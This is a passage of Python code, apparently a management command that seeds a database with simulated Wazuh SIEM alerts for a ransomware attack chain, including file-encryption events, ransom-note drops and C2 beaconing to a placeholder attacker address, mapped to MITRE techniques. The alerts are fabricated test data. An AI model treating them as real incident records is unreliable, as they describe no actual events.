             'Mass file encryption started: C:\\Users\\musawir\\Documents — 847 files renamed to .locked'),
            (WINDOWS_AGENT_ID, WINDOWS_AGENT_NAME, WINDOWS_IP,
             'Ransom note dropped: C:\\Users\\musawir\\Desktop\\README_DECRYPT.txt'),
            (HP_AGENT_ID, HP_AGENT_NAME, HP_IP,
             'Mass file encryption started: C:\\Users\\HP-User\\Documents — 312 files renamed to .locked'),
            (HP_AGENT_ID, HP_AGENT_NAME, HP_IP,
             'Ransom note dropped: C:\\Users\\HP-User\\Desktop\\README_DECRYPT.txt'),
        ]
        for i, (ag_id, ag_name, ag_ip, desc) in enumerate(encryption_events):
            WazuhAlert(
                alert_id=_id('c-ransom'),
                timestamp=t + timedelta(minutes=12, seconds=i * 30),
                rule_id='553', rule_level=15,
                rule_description=f'CRITICAL RANSOMWARE: {desc}',
                rule_groups=['windows', 'ransomware', 'impact'],
                mitre_id=['T1486'],
                mitre_tactic=['impact'],
                mitre_technique=['Data Encrypted for Impact'],
                agent_id=ag_id, agent_name=ag_name, agent_ip=ag_ip,
                win_event_id='4663', win_provider_name='Microsoft-Windows-Security-Auditing',
                full_log=f'[CRITICAL] RANSOMWARE DETECTED: {desc}',
                decoder_name='ossec', location='WinEvtLog',
                raw_data={'data': {'src_ip': ATTACKER_C, 'dest_ip': ag_ip,
                                   'win': {'system': {'eventID': '4663',
                                                       'providerName': 'Microsoft-Windows-Security-Auditing'},
                                           'eventdata': {'objectName': 'README_DECRYPT.txt',
                                                         'accessMask': '0x2'}}}},
            ).save()
            n += 1

        # C2 beaconing back to Tor exit node throughout (t+2, t+8, t+14 min)
        for i, minutes in enumerate([2, 8, 14]):
            ag_id   = WINDOWS_AGENT_ID if i < 2 else HP_AGENT_ID
            ag_name = WINDOWS_AGENT_NAME if i < 2 else HP_AGENT_NAME
            ag_ip   = WINDOWS_IP if i < 2 else HP_IP
            WazuhAlert(
                alert_id=_id('c-c2'),
                timestamp=t + timedelta(minutes=minutes),
                rule_id='87600', rule_level=9,
                rule_description=(
                    f'C2 beaconing detected: outbound connection to known Tor exit node '
                    f'{ATTACKER_C} over port 443'
                ),
                rule_groups=['windows', 'network', 'command_and_control'],
                mitre_id=['T1071.001'],
                mitre_tactic=['command-and-control'],
                mitre_technique=['Application Layer Protocol: Web Protocols'],
                agent_id=ag_id, agent_name=ag_name, agent_ip=ag_ip,
                full_log=(
                    f'OUTBOUND: {ag_ip}:{57000+i} -> {ATTACKER_C}:443 '
                    f'proto=TCP bytes=1240 (Tor exit node)'
                ),
                decoder_name='windows-eventlog', location='WinEvtLog',
                raw_data={'data': {'src_ip': ag_ip, 'dest_ip': ATTACKER_C,
                                   'src_port': str(57000 + i), 'dest_port': '443'}},
            ).save()
            n += 1

        self.stdout.write(self.style.SUCCESS(f'  Chain C complete: {n} alerts inserted'))
        self.stdout.write(f'  Stages: Initial Access (phishing) -> Execution (PowerShell) -> Defense Evasion -> Credential Access -> C2 -> Impact (ransomware)')
        return n
